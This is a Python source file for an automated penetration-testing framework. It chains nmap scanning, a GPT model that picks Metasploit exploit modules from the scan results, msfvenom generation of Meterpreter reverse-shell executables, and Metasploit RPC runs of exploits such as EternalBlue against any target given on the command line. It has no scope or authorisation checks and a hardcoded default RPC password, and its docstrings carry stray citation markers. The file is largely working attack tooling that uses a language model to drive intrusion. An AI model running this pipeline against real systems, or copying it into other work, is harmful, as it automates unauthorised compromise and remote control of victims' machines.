from __future__ import annotations

import argparse
import json
import logging
import os
import subprocess
from dataclasses import dataclass
from typing import Any, Dict, List, Optional, Tuple

try:
    import nmap  # type: ignore
except ImportError:
    nmap = None  # Optional dependency

try:
    from pymetasploit3.msfrpc import MsfRpcClient  # type: ignore
except ImportError:
    MsfRpcClient = None  # Optional dependency

try:
    import openai  # type: ignore
except ImportError:
    openai = None  # Optional dependency

logger = logging.getLogger(__name__)


class NmapScanner:
    """Perform network scanning using the python‑nmap library.

    The python‑nmap module provides a convenient wrapper around the
    ``nmap`` executable.  Once installed via ``pip install python-nmap``
    it allows you to launch scans and parse the results directly in
    Python【621544168098398†L94-L100】.  This class hides the library details
    and returns structured dictionaries for further processing.
    """

    def __init__(self, scan_binary: str = "nmap") -> None:
        if nmap is None:
            raise ImportError(
                "python-nmap is not installed. Please install it with `pip install python-nmap`."
            )
        self.scanner = nmap.PortScanner()
        self.scan_binary = scan_binary

    def scan(self, hosts: str, ports: str, arguments: str = "-sS -sV") -> Dict[str, Any]:
        """Run an Nmap scan and return the parsed result.

        Parameters
        ----------
        hosts: str
            Target host specification.  This can be a single IP, a range
            (e.g. ``192.168.1.0/24``) or a list separated by commas.
        ports: str
            Comma‑separated port specification (e.g. ``1-1024`` or ``22,80,443``).
        arguments: str
            Additional command line arguments for Nmap.  ``-sS`` performs
            a TCP SYN scan and ``-sV`` attempts service/version detection.

        Returns
        -------
        dict
            A dictionary keyed by host with details about discovered
            ports, services and state.
        """
        logger.debug("Starting Nmap scan: hosts=%s ports=%s args=%s", hosts, ports, arguments)
        self.scanner.scan(hosts=hosts, ports=ports, arguments=arguments)
        results: Dict[str, Any] = {}
        for host in self.scanner.all_hosts():
            host_info: Dict[str, Any] = {
                "hostname": self.scanner[host].hostname(),
                "state": self.scanner[host].state(),
                "protocols": {},
            }
            for proto in self.scanner[host].all_protocols():
                ports_data: Dict[int, Any] = {}
                for port in self.scanner[host][proto].keys():
                    ports_data[port] = self.scanner[host][proto][port]
                host_info["protocols"][proto] = ports_data
            results[host] = host_info
        logger.debug("Nmap scan completed: %s", json.dumps(results, indent=2))
        return results


class MetasploitController:
    """Control the Metasploit Framework via its RPC API.

    The Metasploit RPC interface is language agnostic: any language
    supporting HTTPS and MessagePack can drive the framework【437878361015516†L243-L254】.
    The pymetasploit3 library provides a Python wrapper that exposes
    clients, modules, consoles and sessions【162526141194308†L223-L239】.  This
    class encapsulates the typical workflow of connecting to a server,
    selecting modules and running exploits.
    """

    def __init__(self, host: str, port: int, username: str, password: str, ssl: bool = False) -> None:
        if MsfRpcClient is None:
            raise ImportError(
                "pymetasploit3 is not installed. Please install it with `pip install pymetasploit3`."
            )
        logger.debug("Connecting to Metasploit RPC server at %s:%s (SSL=%s)", host, port, ssl)
        # Create the RPC client.  The client will throw if authentication fails.
        self.client = MsfRpcClient(password, server=host, port=port, ssl=ssl, username=username)

    def list_exploits(self) -> List[str]:
        """Return a list of available exploit module names."""
        exploits = self.client.modules.exploit
        logger.debug("Available exploits: %d modules", len(exploits))
        return exploits

    def run_exploit(
        self,
        module_name: str,
        target_host: str,
        payload: str = "windows/meterpreter/reverse_tcp",
        target_port: Optional[int] = None,
        lhost: str = "127.0.0.1",
        lport: int = 4444,
        custom_options: Optional[Dict[str, Any]] = None,
    ) -> Tuple[int, str]:
        """Configure and run a Metasploit exploit against a target.

        Parameters
        ----------
        module_name: str
            The canonical name of the exploit module (e.g. ``windows/smb/ms17_010_eternalblue``).
        target_host: str
            The victim IP address or hostname.
        payload: str
            The payload to deliver.  Meterpreter payloads provide a shell
            and allow post‑exploitation commands【584250191695885†L289-L292】.
        target_port: int, optional
            The port on the target to attack.  If omitted, the exploit’s
            default port is used.
        lhost: str
            The local host/IP for reverse connections.
        lport: int
            The local port for reverse connections.
        custom_options: dict, optional
            Additional module options to set (e.g. credentials).

        Returns
        -------
        tuple of (session_id, output)
            The ID of the created session (or None if no session was created)
            and the console output of running the exploit.
        """
        logger.info(
            "Running exploit %s against %s with payload %s", module_name, target_host, payload
        )
        exploit = self.client.modules.use("exploit", module_name)
        # Set required options
        exploit["RHOSTS"] = target_host
        if target_port is not None:
            exploit["RPORT"] = target_port
        exploit["LHOST"] = lhost
        exploit["LPORT"] = lport
        # Apply custom options if provided
        if custom_options:
            for key, value in custom_options.items():
                exploit[key] = value
        # Determine a compatible payload for the exploit if not provided
        if payload not in exploit.targetpayloads():
            # default to the first supported payload
            payload = exploit.targetpayloads()[0]
            logger.debug("Specified payload not supported; using %s", payload)
        # Launch the module in a new console so we can capture output
        console_id = self.client.consoles.console().cid
        console = self.client.consoles.console(console_id)
        result = console.run_module_with_output(exploit, payload=payload)
        # After running, check for new sessions
        sessions = self.client.sessions.list
        session_id = None
        if sessions:
            # Return the first session id
            session_id = next(iter(sessions.keys()))
            logger.info("Exploit completed; opened session %s", session_id)
        else:
            logger.info("Exploit completed; no session opened")
        return (int(session_id) if session_id else -1, result)


class PayloadGenerator:
    """Generate payloads using msfvenom.

    The Metasploit payload generator allows you to build standalone
    executables or scripts that contain custom shellcode【584250191695885†L243-L260】.
    This class wraps the ``msfvenom`` CLI.  Note that `msfvenom.bat`
    should be in your PATH on Windows.
    """

    def __init__(self, msfvenom_path: str = "msfvenom") -> None:
        self.msfvenom_path = msfvenom_path

    def generate(self, payload: str, lhost: str, lport: int, fmt: str = "exe", output: str = "payload.bin") -> str:
        """Generate a payload file via msfvenom.

        Parameters
        ----------
        payload: str
            The payload identifier (e.g. ``windows/meterpreter/reverse_http``).
        lhost: str
            The IP address for reverse callbacks.
        lport: int
            The port for reverse callbacks.
        fmt: str
            Output format (``exe``, ``psh``, ``raw`` etc).  When `fmt` is
            ``psh``, msfvenom produces a PowerShell script【429884295879044†L9-L22】.
        output: str
            Path to write the generated payload.

        Returns
        -------
        str
            The path to the generated payload file.
        """
        cmd = [
            self.msfvenom_path,
            "-p",
            payload,
            "LHOST={}".format(lhost),
            "LPORT={}".format(lport),
            "-f",
            fmt,
            "-o",
            output,
        ]
        logger.debug("Generating payload: %s", " ".join(cmd))
        result = subprocess.run(cmd, capture_output=True, text=True)
        if result.returncode != 0:
            logger.error("msfvenom failed: %s", result.stderr)
            raise RuntimeError(f"msfvenom failed: {result.stderr}")
        logger.info("Payload generated at %s", output)
        return output


class AttackVectorGenerator:
    """Generate attack vectors using a GPT model.

    To emulate the AutoAttacker approach, this class issues prompts to a
    generative language model.  It takes contextual information such
    as discovered services and recommends exploits.  In a real
    deployment you would maintain context across interactions and
    implement summarisation and planning modules【709148339914254†L91-L100】.
    """

    def __init__(self, api_key: Optional[str] = None, model: str = "gpt-4") -> None:
        if openai is None:
            raise ImportError(
                "openai library is not installed. Please install it with `pip install openai`."
            )
        if api_key:
            openai.api_key = api_key
        self.model = model

    def suggest_exploits(self, scan_results: Dict[str, Any], notes: Optional[str] = None) -> str:
        """Suggest exploit strategies based on scan results.

        Parameters
        ----------
        scan_results: dict
            Parsed Nmap results keyed by host.
        notes: str, optional
            Additional context from the user.

        Returns
        -------
        str
            A text description of recommended exploits and payloads.
        """
        # Build a concise description of the services found
        context_lines: List[str] = []
        for host, info in scan_results.items():
            context_lines.append(f"Host {host} ({info['hostname']}) is {info['state']}")
            for proto, ports in info.get("protocols", {}).items():
                for port, details in ports.items():
                    service = details.get("name", "unknown")
                    state = details.get("state", "unknown")
                    context_lines.append(f"  {proto.upper()} port {port} is {state} running {service}")
        prompt = (
            "You are an experienced penetration tester. Given the following scan "
            "results and notes, suggest a list of Metasploit exploits and payloads "
            "that could be used to gain access. Only include module names and a brief justification.\n\n"
            "Scan results:\n" + "\n".join(context_lines) + "\n\n"
        )
        if notes:
            prompt += f"User notes:\n{notes}\n\n"
        prompt += "Recommendations:\n"
        logger.debug("Sending prompt to GPT: %s", prompt)
        response = openai.ChatCompletion.create(
            model=self.model,
            messages=[{"role": "user", "content": prompt}],
            temperature=0.2,
            max_tokens=300,
        )
        text = response.choices[0].message["content"]  # type: ignore
        logger.debug("GPT response: %s", text)
        return text


@dataclass
class PenTestFramework:
    """High level orchestrator for automated penetration testing."""

    scanner: NmapScanner
    metasploit: MetasploitController
    payloads: PayloadGenerator
    generator: AttackVectorGenerator

    def run(self, target: str, ports: str = "22,80,445") -> None:
        """Execute a basic reconnaissance and exploitation workflow.

        Parameters
        ----------
        target: str
            IP address or CIDR block to scan and attack.
        ports: str
            Ports to include in the scan.  Defaults to a few common
            services (SSH, HTTP and SMB).

        This method performs the following steps:

        1. Performs an Nmap scan against the target hosts.
        2. Uses the GPT model to suggest suitable exploit modules.
        3. Creates a Meterpreter payload with msfvenom.
        4. Runs the first suggested exploit against the first target host.

        See the ``main`` function for usage.  In practice you should
        implement error handling and iterate through all hosts and
        recommendations.
        """
        # 1. Reconnaissance
        scan_results = self.scanner.scan(target, ports)
        # 2. Generate exploit suggestions
        recommendations = self.generator.suggest_exploits(scan_results)
        print("Suggested exploits:\n", recommendations)
        # Parse the first recommendation (naïve extraction)
        module_name = None
        for line in recommendations.splitlines():
            if "/" in line:
                module_name = line.split()[0]
                break
        if not module_name:
            logger.warning("No module suggestions returned by GPT.")
            return
        # 3. Generate a payload (reverse TCP)
        payload_file = self.payloads.generate(
            payload="windows/meterpreter/reverse_tcp", lhost="127.0.0.1", lport=4444, fmt="exe", output="meterpreter.exe"
        )
        # 4. Execute the exploit against the first discovered host
        first_host = next(iter(scan_results.keys()))
        session_id, output = self.metasploit.run_exploit(
            module_name=module_name,
            target_host=first_host,
            payload="windows/meterpreter/reverse_tcp",
            lhost="127.0.0.1",
            lport=4444,
        )
        print(f"Exploit output:\n{output}")
        if session_id != -1:
            print(f"Successfully opened session {session_id}")
        else:
            print("Exploit failed or did not result in a session.")


def main() -> None:
    parser = argparse.ArgumentParser(description="Automated penetration testing framework")
    parser.add_argument("target", help="Target host or CIDR to scan and attack")
    parser.add_argument("--ports", default="22,80,445", help="Ports to scan (default: 22,80,445)")
    parser.add_argument(
        "--msf-host",
        default="127.0.0.1",
        help="Metasploit RPC server host (default: 127.0.0.1)",
    )
    parser.add_argument(
        "--msf-port",
        type=int,
        default=55552,
        help="Metasploit RPC server port (default: 55552)",
    )
    parser.add_argument(
        "--msf-user",
        default="msf",
        help="Metasploit RPC username (default: msf)",
    )
    parser.add_argument(
        "--msf-pass",
        default="abc123",
        help="Metasploit RPC password (default: abc123)",
    )
    parser.add_argument(
        "--openai-key",
        default=None,
        help="OpenAI API key to use for attack vector generation",
    )
    args = parser.parse_args()
    # Configure logging
    logging.basicConfig(level=logging.INFO)
    # Instantiate components
    scanner = NmapScanner()
    metasploit = MetasploitController(
        host=args.msf_host,
        port=args.msf_port,
        username=args.msf_user,
        password=args.msf_pass,
    )
    payloads = PayloadGenerator()
    generator = AttackVectorGenerator(api_key=args.openai_key)
    framework = PenTestFramework(scanner, metasploit, payloads, generator)
    framework.run(args.target, args.ports)


if __name__ == "__main__":
    main()
    